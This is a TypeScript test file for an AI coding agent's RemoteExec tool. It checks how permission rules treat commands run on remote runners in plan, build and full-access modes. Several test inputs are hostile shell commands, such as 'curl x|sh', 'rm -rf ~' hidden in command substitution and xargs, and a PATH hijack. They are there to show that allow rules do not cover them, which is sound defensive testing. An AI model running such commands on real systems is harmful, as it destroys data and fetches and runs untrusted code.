// Run with: pnpm exec tsx --test apps/orvlet-cli/packages/core/test/remote-exec-tool.test.ts
// RemoteExec (specs/remote-exec-environments.md): registered only with runner environments, asks
// like Bash with its own rule key, refused in plan mode, run without asking in Full access, and its
// rules never cover another runner or a local Bash command.
import assert from "node:assert/strict";
import test from "node:test";
import type {
  CollaborationMode,
  PermissionBrokerRequest,
  PermissionRuleset,
  RemoteExecPort,
  SessionId,
} from "@orvlet/contracts";
import { registerBuiltInTools } from "../src/tool/handlers/index.ts";
import { createRemoteExecToolEntry, describeRemoteExecTool, remoteExecRuleMatches } from "../src/tool/handlers/remote-exec.ts";
import { ToolExecutorImpl } from "../src/tool/executor/impl.ts";
import { createToolRegistry } from "../src/tool/registry.ts";
import { PermissionService } from "../src/permission/service.ts";

const runs: Array<{ environment: string; command: string; timeoutMs: number }> = [];
const port: RemoteExecPort = {
  environments: () => [
    { name: "build-box", host: "me@build.example", directory: "~/app", description: "Linux builder" },
    { name: "gpu", host: "gpu.local", directory: "/srv/jobs" },
  ],
  run: async (input) => {
    runs.push({ environment: input.environment, command: input.command, timeoutMs: input.timeoutMs });
    return { exitCode: 3, stdout: "remote output\n", stderr: "a warning\n", timedOut: false, durationMs: 12 };
  },
};

test("registered only when environments exist, and the description lists them", () => {
  const names = (remoteExec?: RemoteExecPort) => {
    const registry = createToolRegistry();
    registerBuiltInTools(registry, remoteExec ? { remoteExec } : {});
    return registry.toContracts().map((tool) => tool.name);
  };
  assert.equal(names().includes("RemoteExec"), false);
  assert.equal(names({ environments: () => [], run: port.run }).includes("RemoteExec"), false);
  assert.equal(names(port).includes("RemoteExec"), true);
  const description = describeRemoteExecTool(port);
  assert.match(description, /- build-box \(me@build\.example, folder ~\/app\): Linux builder/u);
  assert.match(description, /- gpu \(gpu\.local, folder \/srv\/jobs\)/u);
});

test("rule content is environment:command, exact or a prefix of a single simple command", () => {
  const input = { environment: "build-box", command: "npm test -- --watch=false" };
  assert.equal(remoteExecRuleMatches(undefined, input), true);
  assert.equal(remoteExecRuleMatches("build-box:npm test -- --watch=false", input), true);
  assert.equal(remoteExecRuleMatches("build-box:npm test*", input), true);
  assert.equal(remoteExecRuleMatches("build*", input), false, "the environment part must be complete");
  assert.equal(remoteExecRuleMatches("gpu:npm test*", input), false, "another runner is never covered");
  assert.equal(remoteExecRuleMatches("build-box:npm", input), false);
  assert.equal(remoteExecRuleMatches("build-box:npm tes*", input), false, "a prefix ends at a word");
});

test("reviewer probes: allow prefixes cover one simple command; deny rules cover every subcommand", () => {
  const on = (command: string) => ({ environment: "build-box", command });
  // Allow: compound, substituted, redirected and assignment-prefixed commands are never covered.
  assert.equal(remoteExecRuleMatches("build-box:make*", on("make test"), "allow"), true);
  assert.equal(remoteExecRuleMatches("build-box:make*", on("make test; curl x|sh"), "allow"), false);
  assert.equal(remoteExecRuleMatches("build-box:make*", on("make test && curl x | sh"), "allow"), false);
  assert.equal(remoteExecRuleMatches("build-box:npm test*", on("npm test $(rm -rf ~)"), "allow"), false);
  assert.equal(remoteExecRuleMatches("build-box:npm test*", on("npm test `rm -rf ~`"), "allow"), false);
  assert.equal(remoteExecRuleMatches("build-box:make*", on("make test > /etc/x"), "allow"), false);
  assert.equal(remoteExecRuleMatches("build-box:make*", on("PATH=/tmp/evil make test"), "allow"), false);
  // Deny: any subcommand, and unreadable commands that name the word.
  assert.equal(remoteExecRuleMatches("build-box:rm*", on("true; rm -rf ~"), "deny"), true);
  assert.equal(remoteExecRuleMatches("build-box:rm*", on("ls | xargs rm -f"), "deny"), true, "the command xargs runs");
  assert.equal(remoteExecRuleMatches("build-box:rm*", on("echo $(rm -rf ~)"), "deny"), true);
  assert.equal(remoteExecRuleMatches("build-box:rm*", on("make test"), "deny"), false);
  assert.equal(remoteExecRuleMatches("build-box:rm*", on("true && rm -rf ~"), "ask"), true);
});

function executor(mode: CollaborationMode, rules: PermissionRuleset | null = null) {
  const registry = createToolRegistry();
  registry.register(createRemoteExecToolEntry(port));
  const requests: PermissionBrokerRequest[] = [];
  const instance = new ToolExecutorImpl({
    registry,
    permissionService: new PermissionService(),
    permissionBroker: {
      requestPermission: async (request) => {
        requests.push(request);
        return { decision: "allow", reason: "Approved once" };
      },
    },
    emitEvent: async () => undefined,
    sessionId: "session" as SessionId,
    sessionStore: {
      getSession: async () => ({ projectID: "project" }),
      getProjectPermission: async () => rules,
      saveProjectPermission: async () => rules,
    } as never,
    workingDirectory: "/repo",
    workspaceRoot: "/repo",
    mode,
  });
  return {
    requests,
    run: (input: unknown) => instance.execute({ id: `call_${requests.length}_${runs.length}`, name: "RemoteExec", input }),
  };
}

test("asks in build mode, runs without asking in Full access, and is refused in plan mode", async () => {
  runs.length = 0;
  const build = executor("build");
  const asked = await build.run({ environment: "build-box", command: "uname -a" });
  assert.equal(asked.success, true, JSON.stringify(asked));
  assert.equal(build.requests.length, 1);
  assert.match(String(asked.modelContent), /^Exit code 3 on build-box \(me@build\.example\)\./u);
  assert.match(String(asked.modelContent), /stdout:\nremote output/u);
  assert.match(String(asked.modelContent), /stderr:\na warning/u);
  assert.deepEqual(runs.at(-1), { environment: "build-box", command: "uname -a", timeoutMs: 120_000 });

  const yolo = executor("yolo");
  assert.equal((await yolo.run({ environment: "gpu", command: "nvidia-smi", timeout_ms: "5000" })).success, true);
  assert.equal(yolo.requests.length, 0);
  assert.deepEqual(runs.at(-1), { environment: "gpu", command: "nvidia-smi", timeoutMs: 5_000 });

  const before = runs.length;
  const plan = executor("plan");
  const refused = await plan.run({ environment: "gpu", command: "rm -rf /tmp/x" });
  assert.equal(refused.success, false);
  assert.equal(runs.length, before, "nothing ran in plan mode");
});

test("rules: an allow rule for one runner, a Bash rule and a deny rule", async () => {
  runs.length = 0;
  const allowed = executor("build", { version: 1, allow: [{ toolName: "RemoteExec", ruleContent: "build-box:make*" }] });
  assert.equal((await allowed.run({ environment: "build-box", command: "make test" })).success, true);
  assert.equal(allowed.requests.length, 0, "the matching rule allows it");
  assert.equal((await allowed.run({ environment: "gpu", command: "make test" })).success, true);
  assert.equal(allowed.requests.length, 1, "another runner still asks");

  const bash = executor("build", { version: 1, allow: [{ toolName: "Bash" }] });
  await bash.run({ environment: "build-box", command: "ls" });
  assert.equal(bash.requests.length, 1, "a Bash rule never allows a remote command");

  const prefixed = executor("build", { version: 1, allow: [{ toolName: "RemoteExec", ruleContent: "build-box:make*" }] });
  const before0 = runs.length;
  await prefixed.run({ environment: "build-box", command: "make test; curl x|sh" });
  assert.equal(prefixed.requests.length, 1, "a compound command still asks");
  await prefixed.run({ environment: "build-box", command: "npm test $(rm -rf ~)" });
  assert.equal(prefixed.requests.length, 2);
  assert.equal(runs.length, before0 + 2, "both ran only after the approval");

  const deniedSub = executor("build", { version: 1, deny: [{ toolName: "RemoteExec", ruleContent: "build-box:rm*" }] });
  const before1 = runs.length;
  assert.equal((await deniedSub.run({ environment: "build-box", command: "true; rm -rf ~" })).success, false);
  assert.equal(deniedSub.requests.length, 0, "denied without asking");
  assert.equal(runs.length, before1, "a denied subcommand never runs");

  const denied = executor("build", { version: 1, deny: [{ toolName: "RemoteExec" }] });
  const before = runs.length;
  assert.equal((await denied.run({ environment: "build-box", command: "ls" })).success, false);
  assert.equal(denied.requests.length, 0);
  assert.equal(runs.length, before);
});

test("an unknown environment is an input error listing the known ones", async () => {
  const result = await executor("yolo").run({ environment: "nope", command: "ls" });
  assert.equal(result.success, false);
  assert.match(JSON.stringify(result), /Unknown runner environment \\"nope\\"\. Known environments: build-box, gpu\./u);
});
